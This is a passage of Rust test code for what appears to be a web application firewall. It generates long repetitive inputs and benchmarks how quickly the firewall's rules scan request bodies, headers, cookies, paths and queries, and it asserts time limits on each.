    seeds.push(["-", "A"].map(|c| c.repeat(33)).concat().into_bytes());
    seeds.retain(|seed| !seed.is_empty());
    seeds.sort();
    seeds.dedup();
    let every = seeds.join(&b' ');
    seeds.push(every);

    let mut texts = Vec::new();
    for seed in &seeds {
        texts.push(seed.iter().copied().cycle().take(len).collect());
        for filler in [
            "a", " ", "<", "&", "\"", "(", ".", "/", "\\", "a=", "=", "%20",
        ] {
            let start = &seed[..seed.len().min(len / 2)];
            let rest = filler.bytes().cycle().take(len - start.len());
            texts.push(start.iter().copied().chain(rest).collect());
        }
    }
    texts
}

/// Being linear is not enough: a new pattern of the CRS may be slow.
#[test]
#[ignore = "benchmark: run through scripts/perf/firewall_bench.sh"]
fn no_request_costs_much() {
    let checks = all_rules();
    let mut most = BTreeMap::new();
    let mut time = |what: &'static str, head: &[u8], body: &[u8]| {
        let once = || {
            let start = Instant::now();
            black_box(findings(&checks, head, body));
            start.elapsed()
        };
        let known = most.entry(what).or_insert((Duration::ZERO, String::new()));
        let mut time = once();
        // Slow because of the text, or of what else the machine was doing.
        for _ in 0..5 {
            if time > known.0 {
                time = time.min(once());
            }
        }
        if time > known.0 {
            let text = if body.is_empty() { head } else { body };
            let start = String::from_utf8_lossy(&text[..text.len().min(120)]);
            *known = (time, start.into_owned());
        }
    };
    let bodies = [
        ("a form", FORM),
        ("JSON", JSON),
        ("XML", XML),
        ("parts", PARTS),
    ];
    for text in hostile_texts(BODY_WINDOW) {
        for (what, headers) in bodies {
            time(what, &request("POST", "/", headers, &text), &text);
        }
        time(
            "a body",
            &request("POST", "/", "Next-Action: x\r\n", &text),
            &text,
        );
    }
    for mut text in hostile_texts(crate::http_framing::MAX_HEAD - 1024) {
        for byte in text.iter_mut().filter(|b| matches!(b, b'\r' | b'\n')) {
            *byte = b'\t';
        }
        let head = |before: &str, text: &[u8], after: &str| {
            [before.as_bytes(), text, after.as_bytes(), b"\r\n\r\n"].concat()
        };
        let first = "GET / HTTP/1.1\r\nHost: a\r\n";
        time("a header", &head(&format!("{first}X: "), &text, ""), b"");
        time(
            "cookies",
            &head(&format!("{first}Cookie: "), &text, ""),
            b"",
        );
        let headers: Vec<_> = text
            .chunks(12)
            .map(|piece| [b"a:", piece].concat())
            .collect();
        time("headers", &head(first, &headers.join(&b'\n'), ""), b"");
        text.iter_mut()
            .filter(|b| **b == b' ')
            .for_each(|b| *b = b'\t');
        time("a path", &head("GET /", &text, " HTTP/1.1"), b"");
        time("a query", &head("GET /?", &text, " HTTP/1.1"), b"");
    }
    for (what, (time, text)) in &most {
        println!("{what}: {} µs, {text:?}", time.as_micros());
    }
    for (what, (time, _)) in most {
        let is_body = bodies.iter().any(|(body, _)| *body == what) || what == "a body";
        let limit = Duration::from_millis(if is_body { 4 } else { 25 });
        assert!(time < limit, "{what}: {time:?}");
    }
}
